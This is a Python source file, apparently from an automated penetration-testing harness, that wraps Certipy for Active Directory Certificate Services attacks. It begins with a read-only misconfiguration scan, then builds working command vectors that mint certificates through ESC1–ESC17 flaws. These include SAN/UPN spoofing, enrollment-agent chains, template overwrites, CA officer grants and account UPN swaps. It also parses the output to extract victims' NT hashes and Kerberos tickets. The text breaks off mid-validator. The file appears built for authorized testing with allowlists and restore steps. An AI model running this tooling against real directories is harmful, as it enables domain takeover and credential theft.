"""Typed wrapper around Certipy's `find` command: ADCS misconfiguration enumeration.

Certipy (`certipy-ad`, binary `certipy`) reads Active Directory Certificate Services
over authenticated LDAP and, unless `-dc-only` is set, probes the CA and its web
enrollment. `find -vulnerable` reports certificate templates and CAs that are open to
the ESC1..ESC17 escalation classes — the misconfigurations that turn a low-privileged
account into a domain takeover. This is read-only: `find` enumerates, it never writes
to the directory or issues a certificate (the write-capable Certipy verbs are `req`,
`ca`, `template`, `account`, `shadow`, `forge`, `relay` — none of which this harness
runs here). So its action class is auth_traverse: an authenticated read, like a DC-only
SharpHound collection.

Like sharphound.py and netexec.py this is DATA, not free-form: the request model is the
allowlist, every flag a field, no caller can pass a switch that does not exist, and the
runner execs the argument vector with no shell. The login secret (password, NT hash or
AES key) is resolved from the depot at run time, masked in every logged or rendered
command, and passed verbatim only to exec.

NOTE ON THE PARSER: parse_findings reads Certipy's `-stdout` TEXT output, whose section
shape ("Certificate Templates" / "Certificate Authorities", each item carrying a name and
a "[!] Vulnerabilities" block of "ESCx : ..." lines) is documented. Certipy's `-json`
schema is version-specific and was not pinned down against 5.1.0, so we parse the stable
text form. The regexes are deliberately strict (names and ESC ids only) so nothing in a
template's free text can smuggle an argument or an instruction; the parser must still be
validated against a live Certipy 5.1.0 run on the lab DC before the result is trusted.
"""

from __future__ import annotations

import ipaddress
import re
from enum import Enum

from pydantic import BaseModel, ConfigDict, Field, field_validator, model_validator

from .ticketlogin import TicketLogin

from ..policy.scope import ActionClass

# find reads the directory and the CA; it writes nothing. An authenticated read.
ACTION_CLASS = ActionClass.auth_traverse

MAX_FINDINGS = 2000  # a guard on how many templates/CAs a parsed run may yield

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only, never the secret
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^@\s\\/:*?\"<>|\x00-\x1f]{1,256}(@[A-Za-z0-9_.-]{1,253})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"  # the empty-LM placeholder impacket expects

# A certificate-template or CA name as Certipy prints it after "Template Name :" / "CA Name :".
# AD CN rules are liberal, but for a value we will store and show we keep it to a safe set:
# letters, digits, spaces and a few punctuation marks, no control characters.
_NAME = re.compile(r"^[A-Za-z0-9 ._%@()$/\\-]{1,128}$")
_ESC = re.compile(r"\bESC(\d{1,2})\b")
_TEMPLATE_NAME = re.compile(r"^Template Name\s*:\s*(.+?)\s*$", re.I)
_CA_NAME = re.compile(r"^CA Name\s*:\s*(.+?)\s*$", re.I)
_SECTION_TEMPLATES = re.compile(r"^Certificate Templates\s*$", re.I)
_SECTION_CAS = re.compile(r"^Certificate Authorities\s*$", re.I)
_VULN_HEADER = re.compile(r"\[!\]\s*Vulnerabilities", re.I)


class AuthMethod(str, Enum):
    auto = "auto"  # NTLM/Kerberos as Certipy chooses from the inputs
    ntlm = "ntlm"
    kerberos = "kerberos"


class CertipyFindRequest(TicketLogin):
    """A runnable `certipy find`: the target DC, the login, and exactly one secret."""

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str
    dc_ip: str  # -dc-ip: the DC's address, the plan's policy target
    # exactly one secret
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None  # optional, pairs with nt_hash
    aes_key: str | None = None
    use_ccache: bool = False  # Kerberos ticket from the ccache (-k -no-pass)

    auth_method: AuthMethod = AuthMethod.auto
    dc_only: bool = False  # -dc-only: LDAP to the DC only, no CA/web-enrollment probing
    use_ldaps: bool = True  # Certipy defaults to ldaps
    timeout: int = Field(default=10, ge=1, le=120)

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName or user@domain, no spaces or control characters")
        return value

    @field_validator("dc_ip")
    @classmethod
    def _dc_ip(cls, value: str) -> str:
        return str(ipaddress.ip_address(value.strip()))

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if _CONTROL.search(value) or not value:
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _one_secret(self) -> CertipyFindRequest:
        secrets = [self.password is not None, self.nt_hash is not None, self.aes_key is not None, self.use_ccache]
        if sum(secrets) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key, use_ccache (Kerberos ccache)")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"


class CertipyFindSpec(BaseModel):
    """The persistable part of a find: everything but the secret.

    A plan on disk and the evidence log never hold a credential, so the plan stores this.
    It names a depot item (credential_id); the engine reveals the secret at run time and
    calls to_request() to assemble the CertipyFindRequest the runner execs. dc_ip is the
    DC's address, the plan's policy target, so scope and the egress lock check it.
    """

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str
    credential_id: str  # the depot loot item holding the password / NT hash / AES key
    dc_ip: str  # the DC's IP; the plan's policy target
    auth_method: AuthMethod = AuthMethod.auto
    dc_only: bool = False
    use_ldaps: bool = True
    timeout: int = Field(default=10, ge=1, le=120)

    _domain = field_validator("domain")(CertipyFindRequest._domain.__func__)
    _username = field_validator("username")(CertipyFindRequest._username.__func__)
    _dc_ip = field_validator("dc_ip")(CertipyFindRequest._dc_ip.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> CertipyFindRequest:
        """Build the runnable request by adding exactly one secret keyword
        (password=, nt_hash= [+lm_hash=], or aes_key=) resolved from the depot."""
        return CertipyFindRequest(
            domain=self.domain,
            username=self.username,
            dc_ip=self.dc_ip,
            auth_method=self.auth_method,
            dc_only=self.dc_only,
            use_ldaps=self.use_ldaps,
            timeout=self.timeout,
            **secret,
        )


def build_argv(req: CertipyFindRequest, *, mask: bool = False) -> list[str]:
    """The exact argument vector for `certipy find`. mask=True stars the secret.

    -vulnerable keeps only the templates/CAs open to an ESC class; -stdout gives the text
    form parse_findings reads; -enabled and -hide-admins cut published-but-disabled
    templates and admin-only noise. The runner passes this list to exec (no shell).
    """
    stars = "********"
    argv = [
        "certipy", "find",
        "-u", req.username if "@" in req.username else f"{req.username}@{req.domain}",
        "-dc-ip", req.dc_ip,
        "-vulnerable", "-stdout", "-enabled", "-hide-admins",
        "-timeout", str(req.timeout),
    ]
    if req.password is not None:
        argv += ["-p", stars if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-hashes", stars if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["-aes", stars if mask else req.aes_key]
    else:  # use_ccache
        argv += ["-k", "-no-pass"]

    if req.dc_only:
        argv += ["-dc-only"]
    if not req.use_ldaps:
        argv += ["-ldap-scheme", "ldap"]

    # Guard every structural argument; the secret (passed verbatim to exec) is exempt.
    secret_values = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, stars}
    for arg in argv:
        if arg in secret_values:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: CertipyFindRequest) -> str:
    """Command line for the operator to run by hand, with the secret masked."""
    return " ".join(build_argv(req, mask=True))


# ================================================================================================
# ADCS EXPLOITATION: `certipy req` [then `certipy auth`]. Mint a certificate by abusing an ESC the
# `find` above reported, then (by default) authenticate with it to recover the victim's NT hash + a
# TGT. This is the INTRUSIVE counterpart to find, and the certipy twin of the relay's ESC8.
#
# INTERFACES VERIFIED against certipy 5.1.0 (`certipy req -h` / `certipy auth -h`) and its source:
#   req  options used: -ca -template -upn -dns -sid -subject -application-policies -key-size -out,
#        -on-behalf-of + -pfx (ESC3), -retrieve (used by the ESC7 issue flow in the AD-write tier),
#        plus the standard auth/target set (-u -p/-hashes/-k -dc-ip). Minted PFX log line (lib/req.py):
#        "Wrote certificate and private key to '<path>'"; a pending request logs "Request ID is <n>".
#   auth options used: -pfx -dc-ip (-username/-domain are read from the cert when omitted). It logs
#        the NT hash (commands/auth.py): "Got hash for '<upn>': <lm>:<nt>", and the TGT:
#        "Wrote credential cache to '<name>.ccache'".
#
# WHICH ESC EACH OPTION DRIVES (so the model is the allowlist, not a free-for-all):
#   ESC1          -upn / -dns / -sid       (SAN spoofing on a template that lets the enrollee supply it)
#   ESC2          -template (Any Purpose)  (request the over-permissive template directly)
#   ESC3          -template (agent) then -on-behalf-of + -pfx  (enrollment-agent two-cert chain)
#   ESC6          -upn / -sid              (the CA honors an enrollee SAN CA-wide; same shape as ESC1)
#   ESC9 / ESC10  -upn + -sid              (no-security-extension / weak cert mapping)
#   ESC13         -template                (a template bound to a privileged issuance policy)
#   ESC15         -application-policies    (inject e.g. "Client Authentication" on a v1 schema template)
#   ESC17         -subject (+ -application-policies)  (server-auth template, enrollee supplies subject)
# The AD-WRITE ESCs (ESC4 template, ESC7 CA control, ESC9/10/16 account-UPN swap) WRITE to the directory
# first and live in the AD-write tier below. ESC5 (DACL on PKI objects), ESC8/ESC11 (NTLM relay -- the
# relay subsystem), ESC12 (shell/HSM access to the CA host) and ESC14 (altSecurityIdentities write,
# which certipy 5.1.0 detects but has no verb to exploit) are not `certipy req` primitives.

# minting + authenticating with a cert is intrusive, distinct from find's authenticated read.
REQ_ACTION_CLASS = ActionClass.intrusive

_SID = re.compile(r"^S-1-5-[0-9-]{1,100}$")                  # a security identifier (for ESC1/9/10)
_APP_POLICY = re.compile(r"^[A-Za-z0-9 ._-]{1,64}$")          # an OID or a policy display name
_SUBJECT = re.compile(r"^[A-Za-z0-9 ,.=_@-]{1,256}$")         # an X.500 subject, e.g. CN=Administrator
_OBO = re.compile(r"^[A-Za-z0-9_.-]{1,64}\\[^\s\\/:*?\"<>|\x00-\x1f]{1,256}$")  # DOMAIN\victim (ESC3)


class CertipyReqRequest(TicketLogin):
    """A runnable `certipy req` (+ optional `certipy auth`): the CA + template to abuse, the ESC
    options, the target DC, the enrollment login, and exactly one secret. The minted PFX and any
    recovered NT hash are produced by the runner in an ephemeral dir and never ride this model."""

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str
    dc_ip: str                 # -dc-ip: the DC's address; the plan's policy target
    ca: str                    # -ca: the certificate authority name (from `find`)
    template: str              # -template: the vulnerable template (from `find`)
    # ESC-scoped options (each maps to an ESC above; all optional, validated per field)
    upn: str | None = None
    dns: str | None = None
    sid: str | None = None
    subject: str | None = None
    application_policies: list[str] = Field(default_factory=list)
    key_size: int | None = Field(default=None, ge=2048, le=8192)
    # ESC3 (enrollment agent): mint an agent cert off agent_template, then enroll on_behalf_of the
    # victim against `template`. Both are `certipy req`; the agent PFX stays on the runner, shredded.
    agent_template: str | None = None     # the Certificate-Request-Agent template (step 1)
    on_behalf_of: str | None = None       # DOMAIN\victim to impersonate in step 2 (-on-behalf-of)
    authenticate: bool = True  # chain `certipy auth` on the minted PFX to recover the NT hash + TGT
    # exactly one secret (the enrollment login)
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None
    use_ccache: bool = False
    timeout: int = Field(default=30, ge=1, le=300)

    _domain = field_validator("domain")(CertipyFindRequest._domain.__func__)
    _username = field_validator("username")(CertipyFindRequest._username.__func__)
    _dc_ip = field_validator("dc_ip")(CertipyFindRequest._dc_ip.__func__)
    _password = field_validator("password")(CertipyFindRequest._password.__func__)
    _nt = field_validator("nt_hash", "lm_hash")(CertipyFindRequest._nt.__func__)
    _aes = field_validator("aes_key")(CertipyFindRequest._aes.__func__)

    @field_validator("ca", "template")
    @classmethod
    def _name(cls, value: str) -> str:
        value = value.strip()
        if not value or not _NAME.match(value):
            raise ValueError("ca/template: a certificate authority or template name")
        return value

    @field_validator("upn")
    @classmethod
    def _upn(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("upn: a sAMAccountName or user@domain to put in the SAN")
        return value

    @field_validator("dns")
    @classmethod
    def _dns(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().rstrip(".")
        if not _FQDN.match(value):
            raise ValueError("dns: a hostname to put in the SAN")
        return value

    @field_validator("sid")
    @classmethod
    def _sid(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _SID.match(value):
            raise ValueError("sid: a security identifier, e.g. S-1-5-21-...")
        return value

    @field_validator("subject")
    @classmethod
    def _subject(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _SUBJECT.match(value):
            raise ValueError("subject: an X.500 subject, e.g. CN=Administrator")
        return value

    @field_validator("application_policies")
    @classmethod
    def _app_policies(cls, value: list[str]) -> list[str]:
        out = []
        for p in value:
            p = p.strip()
            if not p or p.startswith("-") or not _APP_POLICY.match(p):
                raise ValueError("application_policies: OIDs or policy names (e.g. 'Client Authentication')")
            out.append(p)
        return out

    @field_validator("agent_template")
    @classmethod
    def _agent_template(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not value or not _NAME.match(value):
            raise ValueError("agent_template: the Certificate-Request-Agent template name (ESC3)")
        return value

    @field_validator("on_behalf_of")
    @classmethod
    def _on_behalf_of(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _OBO.match(value):
            raise ValueError("on_behalf_of: the victim as DOMAIN\\account (ESC3)")
        return value

    @model_validator(mode="after")
    def _one_secret(self) -> CertipyReqRequest:
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None,
                self.use_ccache]) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key, use_ccache")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        # ESC3 is a pair: an agent template to enroll AND a victim to act on behalf of. One without
        # the other is a misconfiguration, not a half-exploit.
        if bool(self.agent_template) != bool(self.on_behalf_of):
            raise ValueError("ESC3 needs both agent_template and on_behalf_of (or neither)")
        return self

    def is_esc3(self) -> bool:
        """An ESC3 enrollment-agent chain: mint an agent cert, then enroll on behalf of the victim."""
        return bool(self.agent_template and self.on_behalf_of)

    def agent_request(self) -> CertipyReqRequest:
        """Step 1 of ESC3: the plain `certipy req` for the Certificate-Request-Agent cert, as the
        enrollment login. No on-behalf-of, no SAN spoof -- this cert is the signing agent, not the
        payload; it never authenticates (we only need its key to co-sign step 2)."""
        return self.model_copy(update={
            "template": self.agent_template, "agent_template": None, "on_behalf_of": None,
            "upn": None, "dns": None, "sid": None, "subject": None, "application_policies": [],
            "authenticate": False,
        })

    def action_class(self) -> ActionClass:
        return REQ_ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"


class CertipyReqSpec(BaseModel):
    """The persistable part of a req: everything but the secret. Names a depot credential; the engine
    reveals it at run time and calls to_request(). dc_ip is the plan's policy target."""

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str
    credential_id: str
    dc_ip: str
    ca: str
    template: str
    upn: str | None = None
    dns: str | None = None
    sid: str | None = None
    subject: str | None = None
    application_policies: list[str] = Field(default_factory=list)
    key_size: int | None = Field(default=None, ge=2048, le=8192)
    agent_template: str | None = None   # ESC3 step 1 template
    on_behalf_of: str | None = None     # ESC3 DOMAIN\victim
    authenticate: bool = True
    timeout: int = Field(default=30, ge=1, le=300)

    _domain = field_validator("domain")(CertipyFindRequest._domain.__func__)
    _username = field_validator("username")(CertipyFindRequest._username.__func__)
    _dc_ip = field_validator("dc_ip")(CertipyFindRequest._dc_ip.__func__)
    _name = field_validator("ca", "template")(CertipyReqRequest._name.__func__)
    _upn = field_validator("upn")(CertipyReqRequest._upn.__func__)
    _dns = field_validator("dns")(CertipyReqRequest._dns.__func__)
    _sid = field_validator("sid")(CertipyReqRequest._sid.__func__)
    _subject = field_validator("subject")(CertipyReqRequest._subject.__func__)
    _app = field_validator("application_policies")(CertipyReqRequest._app_policies.__func__)
    _agent = field_validator("agent_template")(CertipyReqRequest._agent_template.__func__)
    _obo = field_validator("on_behalf_of")(CertipyReqRequest._on_behalf_of.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return REQ_ACTION_CLASS

    def to_request(self, **secret) -> CertipyReqRequest:
        return CertipyReqRequest(
            domain=self.domain, username=self.username, dc_ip=self.dc_ip, ca=self.ca,
            template=self.template, upn=self.upn, dns=self.dns, sid=self.sid, subject=self.subject,
            application_policies=list(self.application_policies), key_size=self.key_size,
            agent_template=self.agent_template, on_behalf_of=self.on_behalf_of,
            authenticate=self.authenticate, timeout=self.timeout, **secret,
        )


def build_req_argv(req: CertipyReqRequest, *, mask: bool = False, out_base: str = "cert",
                   obo_pfx: str | None = None, retrieve_id: int | None = None) -> list[str]:
    """The exact `certipy req` argument vector. mask=True stars the enrollment secret. out_base is a
    runner-chosen path (the minted PFX lands at <out_base>.pfx). No shell: the runner execs the list.

    obo_pfx (ESC3 step 2): the agent PFX to co-sign an -on-behalf-of request -- adds
    `-on-behalf-of <victim> -pfx <agent.pfx>`. retrieve_id (ESC7 issue flow): fetch an already-issued
    request by id instead of submitting -- adds `-retrieve <id>` and drops the template/SAN options."""
    stars = "********"
    argv = ["certipy", "req",
            "-u", req.username if "@" in req.username else f"{req.username}@{req.domain}",
            "-dc-ip", req.dc_ip, "-ca", req.ca, "-out", out_base, "-timeout", str(req.timeout)]
    if retrieve_id is not None:
        argv += ["-retrieve", str(retrieve_id)]
    else:
        argv += ["-template", req.template]
    if req.password is not None:
        argv += ["-p", stars if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-hashes", stars if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["-aes", stars if mask else req.aes_key]
    else:  # use_ccache
        argv += ["-k", "-no-pass"]
    if retrieve_id is None:  # SAN/policy options apply only to a fresh submission
        if req.upn:
            argv += ["-upn", req.upn]
        if req.dns:
            argv += ["-dns", req.dns]
        if req.sid:
            argv += ["-sid", req.sid]
        if req.subject:
            argv += ["-subject", req.subject]
        if req.application_policies:
            argv += ["-application-policies", *req.application_policies]
        if req.key_size:
            argv += ["-key-size", str(req.key_size)]
        if req.on_behalf_of and obo_pfx:  # ESC3 step 2: enroll as the agent on behalf of the victim
            argv += ["-on-behalf-of", req.on_behalf_of, "-pfx", obo_pfx]

    # free-form / structural-but-not-SAFE_ARG values are exempt from the injection guard.
    exempt = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, stars,
              req.ca, req.template, req.subject, req.on_behalf_of, obo_pfx, out_base,
              *req.application_policies}
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def build_auth_argv(*, pfx_path: str, dc_ip: str, domain: str | None = None,
                    username: str | None = None) -> list[str]:
    """The `certipy auth` vector the runner chains on the minted PFX. No secret of ours (the cert IS
    the credential); username/domain are read from the cert when omitted. The pfx_path is runner-set."""
    argv = ["certipy", "auth", "-pfx", pfx_path, "-dc-ip", dc_ip]
    if username:
        argv += ["-username", username]
    if domain:
        argv += ["-domain", domain]
    exempt = {pfx_path}
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_req_command(req: CertipyReqRequest) -> str:
    """The `certipy req` command line for the operator, with the enrollment secret masked."""
    return " ".join(build_req_argv(req, mask=True))


_CERTIPY_PFX = re.compile(r"Wrote certificate and private key to '(?P<path>[^']+)'")
_CERTIPY_HASH = re.compile(r"Got hash for '(?P<upn>[^']+)':\s*(?P<lm>[0-9a-fA-F]{32}):(?P<nt>[0-9a-fA-F]{32})")
_CERTIPY_CCACHE = re.compile(r"Wrote credential cache to '(?P<path>[^']+)'")
_CERTIPY_REQID = re.compile(r"Request ID is (?P<id>\d+)")                 # certipy ALWAYS logs this
_CERTIPY_PENDING = re.compile(r"[Cc]ertificate request is (?:still )?pending approval")


def parse_req_submission(stdout: str) -> dict:
    """ESC7 issue flow: the request id certipy always logs (`Request ID is N`), and whether the
    request went PENDING (an officer must issue it before it can be retrieved) or was issued
    immediately (the cert is already in hand -> no issue/retrieve step needed)."""
    out: dict = {"request_id": None, "pending": False}
    m = _CERTIPY_REQID.search(stdout)
    if m:
        out["request_id"] = int(m.group("id"))
    out["pending"] = bool(_CERTIPY_PENDING.search(stdout))
    return out


def parse_req_outcome(stdout: str) -> dict:
    """What `certipy req` produced. pfx_path points at the minted cert+key (a SECRET; the runner
    base64s the file for the depot and shreds it). Metadata-free of the key itself."""
    out: dict = {"pfx_path": None}
    m = _CERTIPY_PFX.search(stdout)
    if m:
        out["pfx_path"] = m.group("path")
    return out


def parse_auth_outcome(stdout: str) -> dict:
    """What `certipy auth` recovered: the victim's NT hash (SECRET -> depot) and the TGT ccache path.
    The NT hash is the durable loot; the ccache is written in the clear and SHREDDED on the runner
    with the rest of the workdir, not stored (ticket reuse would need its own depot kind -- a future
    slice). upn is the identity the cert authenticated as. ccache_path is returned for logging/debug
    only; the runner does not collect it."""
    out: dict = {"nt_hash": None, "lm_hash": None, "upn": None, "ccache_path": None}
    m = _CERTIPY_HASH.search(stdout)
    if m:
        out["upn"] = m.group("upn")
        out["lm_hash"] = m.group("lm").lower()
        out["nt_hash"] = m.group("nt").lower()
    m = _CERTIPY_CCACHE.search(stdout)
    if m:
        out["ccache_path"] = m.group("path")
    return out


# ================================================================================================
# ADCS AD-WRITE EXPLOITATION: the ESCs that MODIFY the directory/CA to open an enrollment window,
# mint through it, then RESTORE. Unlike `req` (which abuses a template `find` already reports
# vulnerable), these WRITE to AD first. Every write is paired with its exact inverse so the window
# is closed in the SAME runner job -- the directory is misconfigured only for the seconds needed to
# enroll. The op records a ChangeRecord (what was written, how to undo it, whether the restore
# succeeded); a failed restore is surfaced loudly with the exact manual revert command, never left
# silently open. This is the certipy twin of the relay's RBCD/shadow-cred AD writes, but the revert
# is a deterministic certipy inverse the runner RUNS, not just a hint for the operator.
#
# INTERFACES VERIFIED against certipy 5.1.0 (`certipy template|ca|account -h` + the command source):
#   template : -template -save-configuration <f> -write-default-configuration [sid]
#              -write-configuration <f> -no-save -force (always -force: the runner has no tty for the
#              "Are you sure (y/N)" prompt). Backup line: "Wrote current configuration for '<t>' to '<f>'".
#              Apply/restore success: "Successfully updated '<t>'".
#   ca       : -ca -enable-template/-disable-template -add-officer/-remove-officer
#              -add-manager/-remove-manager. Success: "Successfully enabled '<t>' on '<ca>'" /
#              "Successfully added officer '<p>' on '<ca>'" (verb added|removed|enabled|disabled).
#   account  : {read,update} -user -upn. read prints "userPrincipalName : <upn>" (absent if unset);
#              update success: "Successfully updated '<sam>'". An empty -upn DELETEs the attribute.
#
# VARIANTS (each a distinct write + inverse; ONE enrollment reveal drives read/setup/req/teardown):
#   ESC4  template overwrite : save config -> write ESC1 default -> req+auth -> restore from backup.
#   ESC7  CA control         : enable a disabled vulnerable template -> req+auth -> disable it;
#                              grant officer/manager -> revert the grant (no auto-mint on its own); OR
#                              issue_request: add-officer -> req (pending, capture request id) ->
#                              `ca -issue-request id` -> `req -retrieve id` + auth -> remove-officer.
#   ESC9 / ESC10 / ESC16  UPN swap : read the controlled account's UPN -> set it to the victim ->
#                              req+auth (the cert maps to the victim) -> restore the UPN (or delete it).
#                              ESC16 is the same mechanism as ESC9 but the CA omits the SID extension
#                              CA-wide, so the UPN swap works against any client-auth template.
# ESC3 (enrollment agent) is a READ-ONLY two-cert mint, so it lives in the `req` tier above, not here.

ADWRITE_ACTION_CLASS = ActionClass.intrusive


class AdWriteVariant(str, Enum):
    esc4 = "esc4"    # certificate-template overwrite
    esc7 = "esc7"    # CA control: enable-template | add-officer | add-manager | issue_request
    esc9 = "esc9"    # account userPrincipalName swap (no security extension)
    esc10 = "esc10"  # account userPrincipalName swap (weak explicit mapping)
    esc16 = "esc16"  # account userPrincipalName swap (security extension disabled CA-wide)


# the account-UPN-swap variants share one mechanism (read -> update -> req -> restore).
_UPN_SWAP_VARIANTS = (AdWriteVariant.esc9, AdWriteVariant.esc10, AdWriteVariant.esc16)


class Esc7Right(str, Enum):
    enable_template = "enable_template"  # enable a disabled vulnerable template, mint, disable it
    add_officer = "add_officer"          # grant ManageCertificates (revertible; no auto-mint alone)
    add_manager = "add_manager"          # grant ManageCA           (revertible; no auto-mint alone)
    issue_request = "issue_request"      # add-officer -> req(pending) -> issue -> retrieve+auth -> ungrant


# the backup file + restore need a stable stem; the runner sets the dir, this names the file in it.
ADWRITE_BACKUP_STEM = "tpl_backup"


class CertipyAdWriteRequest(TicketLogin):
    """A runnable AD-write ESC: the variant, the login (one secret), and the variant's parameters.
    The runner runs read (esc9/10 only) -> setup -> optional req+auth -> teardown, all with this one
    login. Secrets it yields (PFX, NT hash) and the backup file never ride this model."""

    model_config = ConfigDict(extra="forbid")

    variant: AdWriteVariant
    domain: str
    username: str
    dc_ip: str                 # -dc-ip: the DC/CA address; the plan's policy target
    ca: str                    # -ca: the certificate authority (esc4/esc7 mint + esc7 ca writes)
    # exactly one secret (the enrollment login)
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None
    use_ccache: bool = False
    timeout: int = Field(default=60, ge=1, le=600)

    # esc4 / esc7-enable: the template we mint from after the write, with SAN spoof options
    template: str | None = None
    upn: str | None = None
    sid: str | None = None
    application_policies: list[str] = Field(default_factory=list)
    # esc4: who -write-default-configuration grants ESC1 enroll rights to (default: certipy's S-1-5-11)
    esc1_target_sid: str | None = None
    # esc7: exactly one right, and the template name it toggles (for enable_template)
    esc7_right: Esc7Right | None = None
    esc7_template: str | None = None
    # esc9 / esc10: the controlled account whose UPN we swap, and the victim identity to inject
    target_account: str | None = None
    victim_upn: str | None = None

    _domain = field_validator("domain")(CertipyFindRequest._domain.__func__)
    _username = field_validator("username")(CertipyFindRequest._username.__func__)
    _dc_ip = field_validator("dc_ip")(CertipyFindRequest._dc_ip.__func__)
    _password = field_validator("password")(CertipyFindRequest._password.__func__)
    _nt = field_validator("nt_hash", "lm_hash")(CertipyFindRequest._nt.__func__)
    _aes = field_validator("aes_key")(CertipyFindRequest._aes.__func__)
    _ca = field_validator("ca")(CertipyReqRequest._name.__func__)
    _upn = field_validator("upn", "victim_upn")(CertipyReqRequest._upn.__func__)
    _sid = field_validator("sid")(CertipyReqRequest._sid.__func__)
    _app = field_validator("application_policies")(CertipyReqRequest._app_policies.__func__)

    @field_validator("template", "esc7_template")
    @classmethod
    def _tpl(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not value or not _NAME.match(value):
            raise ValueError("template: a certificate template name")
        return value

    @field_validator("target_account")
    @classmethod
    def _target_account(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("target_account: a sAMAccountName, e.g. attacker$ (the account you control)")
        return value

    @field_validator("esc1_target_sid")
    @classmethod
    def _esc1_sid(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _SID.match(value):
            raise ValueError("esc1_target_sid: a security identifier, e.g. S-1-5-21-...")
        return value

    @model_validator(mode="after")
    def _one_secret_and_variant_fields(self) -> CertipyAdWriteRequest:
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None,
                self.use_ccache]) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key, use_ccache")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")

        if self.variant is AdWriteVariant.esc4:
            if not self.template:
                raise ValueError("esc4 needs a template (the one made ESC1-vulnerable and minted from)")
        elif self.variant is AdWriteVariant.esc7:
            if self.esc7_right is None:
                raise ValueError("esc7 needs esc7_right: enable_template | add_officer | add_manager | issue_request")
            if self.esc7_right is Esc7Right.enable_template:
                if not self.esc7_template:
                    raise ValueError("esc7 enable_template needs esc7_template (the template to enable)")
                if not self.template:
                    object.__setattr__(self, "template", self.esc7_template)  # default mint target
            if self.esc7_right is Esc7Right.issue_request and not self.template:
                raise ValueError("esc7 issue_request needs template (the request target, e.g. a "
                                 "manager-approval template)")
        else:  # esc9 / esc10 / esc16 -- the account-UPN-swap family
            if not self.target_account or not self.victim_upn:
